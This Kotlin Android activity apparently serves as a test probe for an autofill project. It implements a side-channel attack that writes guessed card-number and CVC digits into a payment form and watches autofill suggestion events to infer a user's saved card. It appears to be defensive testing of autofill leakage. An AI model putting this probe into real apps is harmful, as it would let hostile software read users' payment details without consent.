package io.github.diegocastroalves.keyless.formtest

import android.app.Activity
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.text.InputType
import android.view.View
import android.view.WindowManager
import android.view.autofill.AutofillManager
import android.view.inputmethod.InputMethodManager
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView

/**
 * What a hostile app would do: a payment form whose own code writes guesses
 * into its fields and asks Android, after each, whether autofill's
 * suggestions still show. If the answer differs between a right and a wrong
 * guess, the app can read a saved card without the user choosing it.
 *
 * Extras: "number" and "code", the guesses for each field, separated by
 * commas. It shows "Probe done number 4=shown 5=hidden code 1=…".
 */
class ProbeActivity : Activity() {
    private val main = Handler(Looper.getMainLooper())
    private val answers = StringBuilder()
    private lateinit var status: TextView

    /** The last thing Android said about each field's suggestions. */
    private val shown = HashMap<View, Boolean>()

    private val callback = object : AutofillManager.AutofillCallback() {
        override fun onAutofillEvent(view: View, event: Int) {
            shown[view] = event == EVENT_INPUT_SHOWN
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        window.setSoftInputMode(WindowManager.LayoutParams.SOFT_INPUT_STATE_VISIBLE)
        val number = EditText(this).apply {
            hint = "Card number"
            inputType = InputType.TYPE_CLASS_NUMBER
            setAutofillHints(View.AUTOFILL_HINT_CREDIT_CARD_NUMBER)
        }
        val code = EditText(this).apply {
            hint = "CVC"
            inputType = InputType.TYPE_CLASS_NUMBER
            setAutofillHints(View.AUTOFILL_HINT_CREDIT_CARD_SECURITY_CODE)
        }
        status = TextView(this).apply { text = "Probing" }
        setContentView(LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            padded()
            addView(status)
            addView(number)
            addView(code)
        })
        getSystemService(AutofillManager::class.java)?.registerCallback(callback)
        val guesses = { name: String -> intent.getStringExtra(name).orEmpty().split(",").filter { it.isNotEmpty() } }
        main.postDelayed({
            probe("number", number, guesses("number")) { probe("code", code, guesses("code")) { status.text = "Probe done$answers" } }
        }, 1500)
    }

    /** Waits for the field's suggestions, then writes each guess in turn. */
    private fun probe(name: String, field: EditText, guesses: List<String>, done: () -> Unit) {
        answers.append(" $name")
        field.requestFocus()
        // The suggestions may show in the keyboard.
        getSystemService(InputMethodManager::class.java)?.showSoftInput(field, 0)
        getSystemService(AutofillManager::class.java)?.requestAutofill(field)
        waitShown(field, 20) { first ->
            answers.append(if (first) " empty=shown" else " empty=hidden")
            next(field, guesses, done)
        }
    }

    private fun waitShown(field: EditText, tries: Int, then: (Boolean) -> Unit) {
        if (shown[field] == true || tries == 0) return then(shown[field] == true)
        main.postDelayed({ waitShown(field, tries - 1, then) }, 500)
    }

    private fun next(field: EditText, guesses: List<String>, done: () -> Unit) {
        val guess = guesses.firstOrNull() ?: return done()
        field.setText(guess)
        main.postDelayed({
            answers.append(" $guess=${if (shown[field] == true) "shown" else "hidden"}")
            field.setText("")
            main.postDelayed({ next(field, guesses.drop(1), done) }, 1000)
        }, 1000)
    }

    override fun onDestroy() {
        getSystemService(AutofillManager::class.java)?.unregisterCallback(callback)
        super.onDestroy()
    }
}
